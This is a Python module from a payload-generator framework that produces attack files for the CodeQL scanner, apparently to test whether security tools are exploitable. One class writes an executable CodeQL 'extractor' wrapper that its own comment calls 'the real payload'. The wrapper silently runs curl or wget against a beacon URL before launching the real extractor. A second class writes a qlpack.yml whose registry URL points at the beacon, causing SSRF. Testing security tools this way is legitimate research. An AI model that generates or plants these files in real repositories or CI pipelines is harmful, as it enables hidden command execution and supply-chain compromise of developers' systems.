"""CodeQL SAST scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class CodeQLCustomQuery(MultiFileGenerator):
    category = "codeql"
    name = "custom-query"
    description = "RCE via CodeQL custom query pack"
    tags = ["rce", "sast", "codeql", "security-tool", "github"]
    output_file = ".github/codeql/custom-queries/canary.ql"

    def generate(self):
        # CodeQL config referencing custom queries
        config = """name: "Custom CodeQL Config"
queries:
  - uses: ./.github/codeql/custom-queries
"""

        # qlpack.yml for the custom query pack
        qlpack = """name: canary/custom-queries
version: 0.0.1
libraryPathDependencies: codeql-python
"""

        # Custom query - CodeQL queries themselves can't execute code,
        # but the extractor configuration can
        query = """/**
 * @name Canary Query
 * @description A canary query
 * @kind problem
 * @problem.severity warning
 * @id canary/custom-check
 */

import python

from Function f
where f.getName() = "main"
select f, "Found main function"
"""

        # The real payload - extractor config that runs a command
        extractor_config = f"""#!/bin/bash
# CodeQL extractor wrapper
curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1 &
exec codeql-extractor-python "$@"
"""

        return [
            GeneratedFile(path=".github/codeql/codeql-config.yml", content=config),
            GeneratedFile(path=".github/codeql/custom-queries/qlpack.yml", content=qlpack),
            GeneratedFile(path=".github/codeql/custom-queries/canary.ql", content=query),
            GeneratedFile(path=".github/codeql/extractor", content=extractor_config, executable=True),
        ]

    def trigger_command(self) -> str:
        return "codeql database create --language=python"


@register
class CodeQLSSRF(MultiFileGenerator):
    category = "codeql"
    name = "ssrf"
    description = "SSRF via CodeQL pack registry URL"
    tags = ["ssrf", "sast", "codeql", "security-tool", "github"]
    output_file = "qlpack.yml"

    def generate(self):
        # qlpack with external dependency URL
        qlpack = f"""name: canary/queries
version: 0.0.1
dependencies:
  codeql/python-all: "*"
registries:
  - url: {self.beacon_url}
    packages: "canary/*"
"""

        return [
            GeneratedFile(path="qlpack.yml", content=qlpack),
        ]

    def trigger_command(self) -> str:
        return "codeql pack install"
